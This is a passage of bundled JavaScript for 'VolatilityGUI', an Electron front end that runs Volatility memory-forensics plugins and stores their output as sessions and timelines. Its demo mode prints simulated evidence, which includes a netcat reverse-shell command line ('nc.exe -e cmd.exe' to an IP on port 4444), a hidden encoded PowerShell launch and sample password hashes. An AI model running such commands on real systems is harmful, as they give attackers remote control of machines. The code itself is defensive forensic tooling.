    const venvVol2 = isWin ? path.join(venvDir, "Scripts", "vol.py") : path.join(venvDir, "bin", "vol.py");
    if (fs.existsSync(venvVol3)) VOL3_CMD = venvVol3;
    if (fs.existsSync(venvVol2)) VOL2_CMD = venvVol2;
  }
}
function isVol3Plugin(pluginName) {
  return pluginName.includes(".") && (pluginName.startsWith("windows.") || pluginName.startsWith("linux.") || pluginName.startsWith("mac."));
}
function runCommand(cmd, args, timeoutMs = 18e4) {
  return new Promise((resolve) => {
    let proc;
    if (cmd.endsWith(".py") && VENV_PYTHON) {
      proc = child_process.spawn(VENV_PYTHON, [cmd, ...args]);
    } else {
      proc = child_process.spawn(cmd, args);
    }
    let stdout = "";
    let stderr = "";
    proc.stdout.on("data", (d) => {
      stdout += d.toString();
    });
    proc.stderr.on("data", (d) => {
      stderr += d.toString();
    });
    const timer = setTimeout(() => {
      proc.kill("SIGTERM");
      resolve({
        stdout,
        stderr: stderr + `
[TIMEOUT] Process killed after ${timeoutMs}ms`,
        exitCode: 124
      });
    }, timeoutMs);
    proc.on("close", (code) => {
      clearTimeout(timer);
      resolve({ stdout, stderr, exitCode: code ?? 1 });
    });
    proc.on("error", () => {
      clearTimeout(timer);
      resolve({ stdout, stderr, exitCode: 1 });
    });
  });
}
function checkAvailable(cmd) {
  return new Promise((resolve) => {
    let actualCmd = cmd;
    let actualArgs = ["--help"];
    if (cmd.endsWith(".py") && VENV_PYTHON) {
      actualCmd = VENV_PYTHON;
      actualArgs = [cmd, "--help"];
    }
    const proc = child_process.spawn(actualCmd, actualArgs);
    let exited = false;
    proc.on("error", () => {
      exited = true;
      resolve(false);
    });
    proc.on("close", (code) => {
      if (!exited) resolve(code === 0 || code === 2);
    });
    setTimeout(() => {
      if (!exited) {
        proc.kill();
        resolve(false);
      }
    }, 5e3);
  });
}
async function checkVolatilityStatus() {
  const [vol2, vol3] = await Promise.all([
    checkAvailable(VOL2_CMD),
    checkAvailable(VOL3_CMD)
  ]);
  return { vol2, vol3, vol2Cmd: VOL2_CMD, vol3Cmd: VOL3_CMD };
}
async function runVolatilityPlugin(filePath, profile, pluginName, extraArgs) {
  const start = Date.now();
  const vol3Plugin = isVol3Plugin(pluginName);
  if (vol3Plugin) {
    const vol3Available = await checkAvailable(VOL3_CMD);
    if (!vol3Available) {
      return {
        success: true,
        output: generateSimulatedOutput(pluginName),
        durationMs: Date.now() - start
      };
    }
    const args2 = ["-f", filePath, pluginName];
    if (extraArgs) args2.push(...extraArgs.trim().split(/\s+/).filter(Boolean));
    const { stdout: stdout2, stderr: stderr2, exitCode: exitCode2 } = await runCommand(VOL3_CMD, args2);
    const durationMs2 = Date.now() - start;
    if (exitCode2 !== 0) {
      return {
        success: false,
        output: [
          `[Command] ${VOL3_CMD} -f "${filePath}" ${pluginName}`,
          `[Exit Code] ${exitCode2}`,
          stdout2 ? `[Output]
${stdout2}` : null,
          stderr2 ? `[Error]
${stderr2}` : null
        ].filter(Boolean).join("\n\n"),
        durationMs: durationMs2,
        error: `Exit code: ${exitCode2}`
      };
    }
    return { success: true, output: (stdout2 || stderr2 || "(No output)").trim(), durationMs: durationMs2 };
  }
  const vol2Available = await checkAvailable(VOL2_CMD);
  if (!vol2Available) {
    return {
      success: true,
      output: generateSimulatedOutput(pluginName),
      durationMs: Date.now() - start
    };
  }
  const args = ["-f", filePath];
  if (profile) args.push(`--profile=${profile}`);
  args.push(pluginName);
  if (extraArgs) args.push(...extraArgs.trim().split(/\s+/).filter(Boolean));
  const { stdout, stderr, exitCode } = await runCommand(VOL2_CMD, args);
  const durationMs = Date.now() - start;
  if (exitCode !== 0) {
    return {
      success: false,
      output: [
        `[Command] ${VOL2_CMD} -f "${filePath}"${profile ? ` --profile=${profile}` : ""} ${pluginName}`,
        `[Exit Code] ${exitCode}`,
        stdout ? `[Output]
${stdout}` : null,
        stderr ? `[Error]
${stderr}` : null
      ].filter(Boolean).join("\n\n"),
      durationMs,
      error: `Exit code: ${exitCode}`
    };
  }
  return { success: true, output: (stdout || stderr || "(No output)").trim(), durationMs };
}
async function detectProfile(filePath) {
  const [vol2Available, vol3Available] = await Promise.all([
    checkAvailable(VOL2_CMD),
    checkAvailable(VOL3_CMD)
  ]);
  if (vol3Available) {
    const { stdout: vol3out, exitCode } = await runCommand(
      VOL3_CMD,
      ["-f", filePath, "windows.info"],
      9e4
    );
    if (exitCode === 0 && vol3out) {
      const majorMatch = vol3out.match(/NtMajorVersion\s+(\d+)/i);
      const minorMatch = vol3out.match(/NtMinorVersion\s+(\d+)/i);
      const is64bit = vol3out.match(/Is64Bit\s+True/i);
      if (majorMatch) {
        const major = parseInt(majorMatch[1]);
        const minor = minorMatch ? parseInt(minorMatch[1]) : 0;
        let osName = `Windows ${major}.${minor}`;
        let v2Profile = null;
        if (major === 10) {
          osName = "Windows 10/11";
          v2Profile = `Win10x64_19041`;
        } else if (major === 6) {
          if (minor === 3) {
            osName = "Windows 8.1";
            v2Profile = is64bit ? `Win8SP1x64` : `Win8SP1x86`;
          } else if (minor === 2) {
            osName = "Windows 8";
            v2Profile = is64bit ? `Win8SP0x64` : `Win8SP0x86`;
          } else if (minor === 1) {
            osName = "Windows 7";
            v2Profile = is64bit ? `Win7SP1x64` : `Win7SP1x86`;
          } else if (minor === 0) {
            osName = "Windows Vista";
            v2Profile = is64bit ? `VistaSP2x64` : `VistaSP2x86`;
          }
        } else if (major === 5) {
          if (minor === 2) {
            osName = "Windows XP x64";
            v2Profile = `WinXPSP2x64`;
          } else if (minor === 1) {
            osName = "Windows XP";
            v2Profile = `WinXPSP3x86`;
          }
        }
        return {
          profile: v2Profile,
          suggestions: v2Profile ? [v2Profile] : [],
          confidence: `Detected via Volatility 3 (${osName} ${is64bit ? "x64" : "x86"})`
        };
      }
    }
    const { stdout: linuxout, exitCode: linuxExit } = await runCommand(
      VOL3_CMD,
      ["-f", filePath, "linux.pslist"],
      6e4
    );
    if (linuxExit === 0 && linuxout?.includes("PID")) {
      return {
        profile: null,
        suggestions: [],
        confidence: "Detected as Linux image — use linux.* plugins in Volatility 3"
      };
    }
  }
  if (!vol2Available) {
    return {
      profile: null,
      suggestions: [],
      confidence: "No Volatility tools detected. Install them via the Tools menu, then re-run detection. Demo mode is active."
    };
  }
  const { stdout } = await runCommand(VOL2_CMD, ["-f", filePath, "imageinfo"], 12e4);
  const suggestions = [];
  let topProfile = null;
  const match = stdout.match(/Suggested Profile\(s\)\s*:\s*(.+)/i);
  if (match) {
    const raw = match[1].split(",").map((s) => s.trim()).filter(Boolean);
    suggestions.push(...raw);
    topProfile = raw[0] ?? null;
  }
  return {
    profile: topProfile,
    suggestions,
    confidence: topProfile ? "Detected via Volatility 2 imageinfo" : "imageinfo ran but no profile found"
  };
}
function extractTimelineEvents(pluginName, output, _category) {
  const events = [];
  const lines = output.split("\n");
  const tsPattern = /(\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}(?:\s+UTC[+-]\d+)?)/;
  for (const line of lines) {
    if (line.includes("[SUSPICIOUS]") || line.includes("[HOOKED]")) {
      const tsMatch = line.match(tsPattern);
      events.push({
        timestamp: tsMatch ? tsMatch[1] : null,
        eventType: "suspicious",
        description: line.trim(),
        source: pluginName
      });
    } else if (line.includes("HOOK") || line.includes("injection") || line.includes("MZ header")) {
      events.push({
        timestamp: null,
        eventType: "malware",
        description: line.trim(),
        source: pluginName
      });
    } else {
      const tsMatch = line.match(tsPattern);
      if (tsMatch && line.trim().length > 20) {
        events.push({
          timestamp: tsMatch[1],
          eventType: "info",
          description: line.trim(),
          source: pluginName
        });
      }
    }
  }
  return events.slice(0, 500);
}
const W = "\\";
const S = "/";
function generateSimulatedOutput(pluginName, _profile) {
  const plugin = getPluginByName(pluginName);
  plugin?.category ?? categoryForPlugin(pluginName);
  const HEADER = "Volatility Foundation Volatility Framework 2.6.1\n";
  const SEP = "------------------ -------------------- ------ ------ ------ -------- ------ ------ ------------------------------ ------------------------------\n";
  const simulators = {
    pslist: () => HEADER + "Offset(V)          Name                    PID   PPID   Thds     Hnds Sess  Wow64 Start                          Exit\n" + SEP + "0xfffffa8000ca0040 System                    4      0     95      544 ------      0 2024-01-15 08:23:11 UTC+0000   \n0xfffffa8001028b30 smss.exe                284      4      2       30 ------      0 2024-01-15 08:23:11 UTC+0000   \n0xfffffa80011d6060 csrss.exe               368    360      9      531      0      0 2024-01-15 08:23:14 UTC+0000   \n0xfffffa80012d3b30 wininit.exe             412    360      3       77      0      0 2024-01-15 08:23:14 UTC+0000   \n0xfffffa8001318060 services.exe            488    412      7      213      0      0 2024-01-15 08:23:15 UTC+0000   \n0xfffffa8001325060 lsass.exe               496    412      7      635      0      0 2024-01-15 08:23:15 UTC+0000   \n0xfffffa80013d3600 svchost.exe             624    488     11      353      0      0 2024-01-15 08:23:16 UTC+0000   \n0xfffffa80014c7060 svchost.exe             716    488     10      278      0      0 2024-01-15 08:23:16 UTC+0000   \n0xfffffa8001692b30 explorer.exe           2176   2084     33      838      1      0 2024-01-15 08:24:02 UTC+0000   \n0xfffffa800176cb30 cmd.exe                2948   2176      1       23      1      0 2024-01-15 09:01:44 UTC+0000   \n0xfffffa8001783b30 powershell.exe         3124   2948      8      352      1      0 2024-01-15 09:02:11 UTC+0000   \n0xfffffa80017aab30 nc.exe                 3456   3124      1       47      1      0 2024-01-15 09:04:33 UTC+0000   \n[DEMO MODE] Volatility not installed — showing simulated output. Install via Tools → Install Volatility.",
    pstree: () => HEADER + "Name                                                  Pid   PPid   Thds   Hnds Time\n-------------------------------------------------- ------ ------ ------ ------ ----\n 0xfffffa8000ca0040:System                              4      0     95    544 2024-01-15 08:23:11 UTC+0000\n. 0xfffffa8001028b30:smss.exe                        284      4      2     30 2024-01-15 08:23:11 UTC+0000\n.. 0xfffffa80011d6060:csrss.exe                      368    360      9    531 2024-01-15 08:23:14 UTC+0000\n... 0xfffffa8001318060:services.exe                  488    412      7    213 2024-01-15 08:23:15 UTC+0000\n.... 0xfffffa80013d3600:svchost.exe                  624    488     11    353 2024-01-15 08:23:16 UTC+0000\n 0xfffffa8001692b30:explorer.exe                    2176   2084     33    838 2024-01-15 08:24:02 UTC+0000\n. 0xfffffa800176cb30:cmd.exe                         2948   2176      1     23 2024-01-15 09:01:44 UTC+0000\n.. 0xfffffa8001783b30:powershell.exe                 3124   2948      8    352 2024-01-15 09:02:11 UTC+0000\n... 0xfffffa80017aab30:nc.exe                        3456   3124      1     47 2024-01-15 09:04:33 UTC+0000\n[DEMO MODE] Volatility not installed — showing simulated output.",
    netscan: () => HEADER + "Offset(P)          Proto    Local Address                  Foreign Address      State            Pid      Owner          Created\n0x13e22e010        TCPv4    0.0.0.0:49156                  0.0.0.0:0            LISTENING        488      services.exe   2024-01-15 08:23:15 UTC+0000\n0x13e241010        TCPv4    0.0.0.0:135                    0.0.0.0:0            LISTENING        808      svchost.exe    2024-01-15 08:23:17 UTC+0000\n0x13e248300        TCPv4    192.168.1.105:49212            192.168.1.1:445      ESTABLISHED      4        System         2024-01-15 08:23:44 UTC+0000\n0x13e251b10        TCPv4    192.168.1.105:49367            10.0.0.42:4444       ESTABLISHED      3456     nc.exe         2024-01-15 09:04:33 UTC+0000\n0x13e258190        TCPv4    192.168.1.105:49368            185.220.101.42:443   CLOSE_WAIT       3456     nc.exe         2024-01-15 09:05:12 UTC+0000\n[DEMO MODE] Volatility not installed — showing simulated output.",
    malfind: () => HEADER + "Process: powershell.exe Pid: 3124 Address: 0x1c0000\nVad Tag: VadS Protection: PAGE_EXECUTE_READWRITE\nFlags: PrivateMemory: 1, Protection: 6\n\n0x001c0000  4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00   MZ..............\n[SUSPICIOUS] MZ header found in executable region - possible process injection\n[SUSPICIOUS] PAGE_EXECUTE_READWRITE memory segment\n\nProcess: nc.exe Pid: 3456 Address: 0x2f0000\nVad Tag: VadS Protection: PAGE_EXECUTE_READWRITE\n[SUSPICIOUS] Executable writable memory region detected\n[DEMO MODE] Volatility not installed — showing simulated output.",
    hashdump: () => HEADER + "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\nGuest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\nuser1:1003:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::\n[DEMO MODE] Volatility not installed — showing simulated output.",
    imageinfo: () => HEADER + "INFO    : volatility.debug    : Determining profile based on KDBG search...\n          Suggested Profile(s) : Win7SP1x64, Win7SP0x64, Win2008R2SP1x64_23418\n                     AS Layer1 : WindowsAMD64PagedMemory (Kernel AS)\n                     AS Layer2 : FileAddressSpace (" + S + "path" + S + "to" + S + "memory.dmp)\n          Number of Processors : 2\n           Image date and time : 2024-01-15 09:05:44 UTC+0000\n[DEMO MODE] Volatility not installed — showing simulated output.",
    hivelist: () => HEADER + "Virtual            Physical           Name\n------------------ ------------------ ----\n0xfffff8a000035010 0x000000002d44f010 " + W + "REGISTRY" + W + "MACHINE" + W + "SYSTEM\n0xfffff8a000459010 0x000000002ea15010 " + W + "REGISTRY" + W + "MACHINE" + W + "SOFTWARE\n[DEMO MODE] Volatility not installed — showing simulated output.",
    filescan: () => HEADER + "Offset(P)            #Ptr   #Hnd Access Name\n0x0000000013e143c0      1      1 R--r-d " + W + "Windows" + W + "System32" + W + "ntdll.dll\n0x000000001401df20      1      0 R--rwd " + W + "Users" + W + "user1" + W + "AppData" + W + "Local" + W + "Temp" + W + "payload.exe\n[DEMO MODE] Volatility not installed — showing simulated output.",
    svcscan: () => HEADER + "Service Name: evil_svc\nDisplay Name: Windows Update Helper Service\nState: SERVICE_STOPPED\nBinary Path: C:" + W + "Windows" + W + "System32" + W + "drivers" + W + "svchost32.sys\n[SUSPICIOUS] Unusual service name matching legitimate service pattern\n[DEMO MODE] Volatility not installed — showing simulated output.",
    cmdline: () => HEADER + "powershell.exe pid: 3124\nCommand line : powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0A...\n[SUSPICIOUS] Base64-encoded PowerShell command detected\nnc.exe pid:    3456\nCommand line : nc.exe -e cmd.exe 10.0.0.42 4444\n[SUSPICIOUS] Reverse shell command line detected\n[DEMO MODE] Volatility not installed — showing simulated output.",
    ssdt: () => HEADER + "[x64] Table @ 0xfffff80002cca080\n[HOOKED]  3 0xf92000000041000 UNKNOWN   NtOpenProcess -> HOOK at 0xf920000000410000\n[DEMO MODE] Volatility not installed — showing simulated output.",
    modules: () => HEADER + "0xfffff88001062000 svchost32.sys  0xfffff88001062000 0x5000 " + W + "System32" + W + "drivers" + W + "svchost32.sys\n[SUSPICIOUS] Unknown driver: svchost32.sys\n[DEMO MODE] Volatility not installed — showing simulated output.",
    apihooks: () => HEADER + "Hook mode: Kernel\nHook type: Inline/Trampoline\nSymbol: ntdll.dll!ZwQueryInformationProcess\nHooking module: svchost32.sys\n[SUSPICIOUS] Kernel inline hook on ZwQueryInformationProcess - rootkit behavior detected\n[DEMO MODE] Volatility not installed — showing simulated output.",
    "windows.pslist": () => "Volatility 3 Framework\n\nPID	PPID	ImageFileName	Offset	Threads	Handles\n4	0	System	0x818e8040	95	544\n488	412	services.exe	0xc18e5060	7	213\n2176	2084	explorer.exe	0xd18e6b30	33	838\n3456	3124	nc.exe	0xe18e7b30	1	47\n[DEMO MODE] Volatility 3 not installed — showing simulated output.",
    "windows.netscan": () => "Volatility 3 Framework\n\nOffset	Proto	LocalAddr	LocalPort	ForeignAddr	ForeignPort	State	PID	Owner\n0x13e251b10	TCPv4	192.168.1.105	49367	10.0.0.42	4444	ESTABLISHED	3456	nc.exe\n0x13e258190	TCPv4	192.168.1.105	49368	185.220.101.42	443	CLOSE_WAIT	3456	nc.exe\n[DEMO MODE] Volatility 3 not installed — showing simulated output.",
    "windows.malfind": () => "Volatility 3 Framework\n\nPID	Process	Address	Size	Protection	Filename\n3124	powershell.exe	0x1c0000	0x10000	PAGE_EXECUTE_READWRITE	\n3456	nc.exe	0x2f0000	0x5000	PAGE_EXECUTE_READWRITE	\n[DEMO MODE] Volatility 3 not installed — showing simulated output.",
    "windows.hashdump": () => "Volatility 3 Framework\n\nUser	rid	lmhash	nthash\nAdministrator	500	aad3b435b51404eeaad3b435b51404ee	31d6cfe0d16ae931b73c59d7e0c089c0\n[DEMO MODE] Volatility 3 not installed — showing simulated output.",
    "windows.info": () => "Volatility 3 Framework\n\nVariable	Value\nKernel Base	0xf80002a5e000\nDTB	0x187000\nSymbols	file:///volatility3/symbols/windows/ntkrnlmp.pdb\nIs64Bit	True\nIsPAE	False\nNtSystemRoot	C:\\Windows\nNtMajorVersion	6\nNtMinorVersion	1\n[DEMO MODE] Volatility 3 not installed — showing simulated output."
  };
  const simFn = simulators[pluginName];
  if (simFn) return simFn();
  return `[DEMO MODE] Plugin "${pluginName}" simulated output.
No real Volatility installation found.
Install Volatility via Tools → Install Volatility to run live analysis.`;
}
const router$2 = express.Router();
function getUploadDir() {
  return process.env["DESKTOP_UPLOAD_DIR"] ?? path.join(process.cwd(), "uploads");
}
function diskStorage() {
  return multer.diskStorage({
    destination: (_req, _file, cb) => cb(null, getUploadDir()),
    filename: (_req, file, cb) => {
      const unique = Date.now() + "-" + Math.round(Math.random() * 1e9);
      cb(null, unique + path.extname(file.originalname));
    }
  });
}
const upload = multer({
  storage: diskStorage(),
  limits: { fileSize: 64 * 1024 * 1024 * 1024 }
});
const chunkUpload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 50 * 1024 * 1024 }
});
router$2.get("/sessions", (_req, res) => {
  const db = getDb();
  const sessions = db.select().from(sessionsTable).orderBy(drizzleOrm.desc(sessionsTable.createdAt)).all();
  res.json(sessions);
});
router$2.post("/sessions", (req, res) => {
  const { name } = req.body;
  if (!name || typeof name !== "string") {
    res.status(400).json({ error: "validation_error", message: "name is required" });
    return;
  }
  const db = getDb();
  const [session] = db.insert(sessionsTable).values({ name, status: "created" }).returning().all();
  res.status(201).json(session);
});
router$2.get("/sessions/:id", (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const db = getDb();
  const [session] = db.select().from(sessionsTable).where(drizzleOrm.eq(sessionsTable.id, id)).all();
  if (!session) {
    res.status(404).json({ error: "not_found" });
    return;
  }
  res.json(session);
});
router$2.delete("/sessions/:id", (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const db = getDb();
  const [session] = db.delete(sessionsTable).where(drizzleOrm.eq(sessionsTable.id, id)).returning().all();
  if (!session) {
    res.status(404).json({ error: "not_found" });
    return;
  }
  if (session.filePath && fs.existsSync(session.filePath)) {
    try {
      fs.unlinkSync(session.filePath);
    } catch {
    }
  }
  const chunkDir = path.join(getUploadDir(), `chunks_${id}`);
  if (fs.existsSync(chunkDir)) {
    fs.rmSync(chunkDir, { recursive: true, force: true });
  }
  res.sendStatus(204);
});
router$2.post("/sessions/:id/upload", upload.single("file"), async (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  if (!req.file) {
    res.status(400).json({ error: "no_file" });
    return;
  }
  const db = getDb();
  const [session] = db.select().from(sessionsTable).where(drizzleOrm.eq(sessionsTable.id, id)).all();
  if (!session) {
    res.status(404).json({ error: "not_found" });
    return;
  }
  db.update(sessionsTable).set({ fileName: req.file.originalname, filePath: req.file.path, status: "ready" }).where(drizzleOrm.eq(sessionsTable.id, id)).run();
  let detectedProfile = null;
  let profileSuggestions = [];
  let profileConfidence = null;
  try {
    const result = await detectProfile(req.file.path);
    detectedProfile = result.profile;
    profileSuggestions = result.suggestions;
    profileConfidence = result.confidence;
    if (result.profile) {
      db.update(sessionsTable).set({ profile: result.profile }).where(drizzleOrm.eq(sessionsTable.id, id)).run();
    }
  } catch {
  }
  res.json({
    success: true,
    fileName: req.file.originalname,
    filePath: req.file.path,
    fileSize: req.file.size,
    profile: detectedProfile,
    profileSuggestions,
    profileConfidence
  });
});
router$2.post(
  "/sessions/:id/upload-chunk",
  chunkUpload.single("chunk"),
  async (req, res) => {
    const id = parseInt(req.params.id, 10);
    if (isNaN(id)) {
      res.status(400).json({ error: "invalid_params" });
      return;
    }
    if (!req.file?.buffer) {
      res.status(400).json({ error: "no_chunk" });
      return;
    }
    const chunkIndex = parseInt(req.body.chunkIndex ?? "0", 10);
    const totalChunks = parseInt(req.body.totalChunks ?? "1", 10);
    const chunkDir = path.join(getUploadDir(), `chunks_${id}`);
    if (!fs.existsSync(chunkDir)) {
      fs.mkdirSync(chunkDir, { recursive: true });
    }
    fs.writeFileSync(path.join(chunkDir, `chunk_${chunkIndex}`), req.file.buffer);
    res.json({ received: chunkIndex, totalChunks });
  }
);
router$2.post("/sessions/:id/upload-finalize", async (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const fileName = req.body.fileName ?? "memory.raw";
  const totalChunks = parseInt(req.body.totalChunks ?? "1", 10);
  const chunkDir = path.join(getUploadDir(), `chunks_${id}`);
  if (!fs.existsSync(chunkDir)) {
    res.status(400).json({ error: "no_chunks" });
    return;
  }
  const unique = Date.now() + "-" + Math.round(Math.random() * 1e9);
  const finalPath = path.join(getUploadDir(), unique + path.extname(fileName));
  const writeStream = fs.createWriteStream(finalPath);
  try {
    for (let i = 0; i < totalChunks; i++) {
      const chunkPath = path.join(chunkDir, `chunk_${i}`);
      if (!fs.existsSync(chunkPath)) {
        res.status(400).json({ error: "missing_chunk", message: `Missing chunk ${i}` });
        return;
      }
      writeStream.write(fs.readFileSync(chunkPath));
    }
    writeStream.end();
    await new Promise((resolve, reject) => {
      writeStream.on("finish", resolve);
      writeStream.on("error", reject);
    });
    fs.rmSync(chunkDir, { recursive: true, force: true });
  } catch {
    res.status(500).json({ error: "assembly_failed" });
    return;
  }
  const fileStats = fs.statSync(finalPath);
  const db = getDb();
  db.update(sessionsTable).set({ fileName, filePath: finalPath, status: "ready" }).where(drizzleOrm.eq(sessionsTable.id, id)).run();
  let detectedProfile = null;
  let profileSuggestions = [];
  let profileConfidence = null;
  try {
    const result = await detectProfile(finalPath);
    detectedProfile = result.profile;
    profileSuggestions = result.suggestions;
    profileConfidence = result.confidence;
    if (result.profile) {
      db.update(sessionsTable).set({ profile: result.profile }).where(drizzleOrm.eq(sessionsTable.id, id)).run();
    }
  } catch {
  }
  res.json({
    success: true,
    fileName,
    filePath: finalPath,
    fileSize: fileStats.size,
    profile: detectedProfile,
    profileSuggestions,
    profileConfidence
  });
});
router$2.post("/sessions/:id/profile", async (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const db = getDb();
  const [session] = db.select().from(sessionsTable).where(drizzleOrm.eq(sessionsTable.id, id)).all();
  if (!session) {
    res.status(404).json({ error: "not_found" });
    return;
  }
  const filePath = session.filePath || "/demo/memory.dmp";
  const result = await detectProfile(filePath);
  if (result.profile) {
    db.update(sessionsTable).set({ profile: result.profile }).where(drizzleOrm.eq(sessionsTable.id, id)).run();
  }
  res.json(result);
});
router$2.get("/sessions/:id/summary", (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const db = getDb();
  const [session] = db.select().from(sessionsTable).where(drizzleOrm.eq(sessionsTable.id, id)).all();
  if (!session) {
    res.status(404).json({ error: "not_found" });
    return;
  }
  const runs = db.select().from(pluginRunsTable).where(drizzleOrm.eq(pluginRunsTable.sessionId, id)).all();
  const successfulRuns = runs.filter((r) => r.status === "success").length;
  const failedRuns = runs.filter((r) => r.status === "error").length;
  const pluginsByCategory = {};
  for (const run of runs) {
    pluginsByCategory[run.category] = (pluginsByCategory[run.category] || 0) + 1;
  }
  res.json({
    sessionId: id,
    totalRuns: runs.length,
    successfulRuns,
    failedRuns,
    pluginsByCategory,
    profile: session.profile
  });
});
const router$1 = express.Router();
router$1.get("/plugins", (_req, res) => {
  res.json(ALL_PLUGINS);
});
router$1.get("/sessions/:id/runs", (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const db = getDb();
  const runs = db.select().from(pluginRunsTable).where(drizzleOrm.eq(pluginRunsTable.sessionId, id)).orderBy(pluginRunsTable.createdAt).all();
  res.json(runs);
});
router$1.post("/sessions/:id/runs", async (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const { pluginName, profile, args } = req.body;
  if (!pluginName) {
    res.status(400).json({ error: "invalid_body", message: "pluginName is required" });
    return;
  }
  const db = getDb();
  const [session] = db.select().from(sessionsTable).where(drizzleOrm.eq(sessionsTable.id, id)).all();
  if (!session) {
    res.status(400).json({ error: "session_not_found" });
    return;
  }
  const category = categoryForPlugin(pluginName);
  const effectiveProfile = profile ?? session.profile ?? null;
  const startedAt = (/* @__PURE__ */ new Date()).toISOString();
  const [run] = db.insert(pluginRunsTable).values({
    sessionId: id,
    pluginName,
    category,
    profile: effectiveProfile ?? void 0,
    args: args ?? void 0,
    status: "running",
    startedAt
  }).returning().all();
  const filePath = session.filePath || "/demo/memory.dmp";
  try {
    const result = await runVolatilityPlugin(filePath, effectiveProfile, pluginName, args ?? "");
    const completedAt = (/* @__PURE__ */ new Date()).toISOString();
    const durationMs = startedAt ? new Date(completedAt).getTime() - new Date(startedAt).getTime() : null;
    db.update(pluginRunsTable).set({
      status: result.success ? "success" : "error",
      output: result.output,
      completedAt,
      durationMs: durationMs ?? void 0
    }).where(drizzleOrm.eq(pluginRunsTable.id, run.id)).run();
    if (result.success && result.output) {
      const events = extractTimelineEvents(pluginName, result.output, category);
      if (events.length > 0) {
        db.insert(timelineEventsTable).values(
          events.map((e) => ({
            sessionId: id,
            timestamp: e.timestamp ?? void 0,
            eventType: e.eventType,
            description: e.description,
            source: e.source,
            data: e.data ?? void 0
          }))
        ).run();
      }
    }
    db.update(sessionsTable).set({ status: "ready" }).where(drizzleOrm.eq(sessionsTable.id, id)).run();
    const [updatedRun] = db.select().from(pluginRunsTable).where(drizzleOrm.eq(pluginRunsTable.id, run.id)).all();
    res.json(updatedRun);
  } catch (err) {
    db.update(pluginRunsTable).set({ status: "error", output: String(err), completedAt: (/* @__PURE__ */ new Date()).toISOString() }).where(drizzleOrm.eq(pluginRunsTable.id, run.id)).run();
    res.status(500).json({ error: "plugin_error", message: String(err) });
  }
});
router$1.get("/sessions/:id/runs/:runId", (req, res) => {
  const id = parseInt(req.params.id, 10);
  const runId = parseInt(req.params.runId, 10);
  if (isNaN(id) || isNaN(runId)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const db = getDb();
  const [run] = db.select().from(pluginRunsTable).where(drizzleOrm.and(drizzleOrm.eq(pluginRunsTable.id, runId), drizzleOrm.eq(pluginRunsTable.sessionId, id))).all();
  if (!run) {
    res.status(404).json({ error: "not_found" });
    return;
  }
  res.json(run);
});
router$1.get("/sessions/:id/timeline", (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (isNaN(id)) {
    res.status(400).json({ error: "invalid_params" });
    return;
  }
  const db = getDb();
  const events = db.select().from(timelineEventsTable).where(drizzleOrm.eq(timelineEventsTable.sessionId, id)).orderBy(timelineEventsTable.timestamp).all();
  res.json(events);
});
const router = express.Router();
router.get("/health", async (_req, res) => {
  const status = await checkVolatilityStatus();
  res.json({
    status: "ok",
    mode: "desktop",
    volatility: {
      vol2: status.vol2,
      vol3: status.vol3,
      vol2Cmd: status.vol2Cmd,
      vol3Cmd: status.vol3Cmd
    }
  });
});
async function startServer(opts) {
  const { port, uploadDir, dbPath } = opts;
  if (!fs.existsSync(uploadDir)) {
    fs.mkdirSync(uploadDir, { recursive: true });
  }
  initDb(dbPath);
  const userDataPath = path.dirname(dbPath);
  configureVolatilityPaths({
    userDataPath
  });
  process.env["DESKTOP_UPLOAD_DIR"] = uploadDir;
  const app = express();
  app.use(cors({ origin: "*" }));
  app.use(express.json({ limit: "10mb" }));
  app.use(express.urlencoded({ extended: true, limit: "10mb" }));
  app.use("/api", router);
  app.use("/api", router$2);
  app.use("/api", router$1);
  app.get("/", (_req, res) => {
    res.json({ status: "ok", version: "1.0.0", mode: "desktop" });
  });
  await new Promise((resolve) => {
    app.listen(port, "127.0.0.1", () => {
      resolve();
    });
  });
}
let serverPort = null;
function findFreePort() {
  return new Promise((resolve, reject) => {
    const srv = net__namespace.createServer();
    srv.listen(0, "127.0.0.1", () => {
      const addr = srv.address();
      srv.close(() => resolve(addr.port));
    });
    srv.on("error", reject);
  });
}
async function createWindow() {
  const mainWindow = new electron.BrowserWindow({
    width: 1400,
    height: 900,
    minWidth: 1100,
    minHeight: 700,
    show: false,
    autoHideMenuBar: true,
    titleBarStyle: process.platform === "darwin" ? "hiddenInset" : "default",
    backgroundColor: "#09090b",
    webPreferences: {
      preload: path.join(__dirname, "../preload/index.js"),
      sandbox: false,
      contextIsolation: true,
      nodeIntegration: false,
      webSecurity: false
    },
    title: "VolatilityGUI — Memory Forensics"
  });
  mainWindow.on("ready-to-show", () => {
    mainWindow.show();
  });
  mainWindow.webContents.setWindowOpenHandler((details) => {
    electron.shell.openExternal(details.url);
    return { action: "deny" };
  });
  if (is.dev && process.env["ELECTRON_RENDERER_URL"]) {
    mainWindow.loadURL(process.env["ELECTRON_RENDERER_URL"]);
  } else {
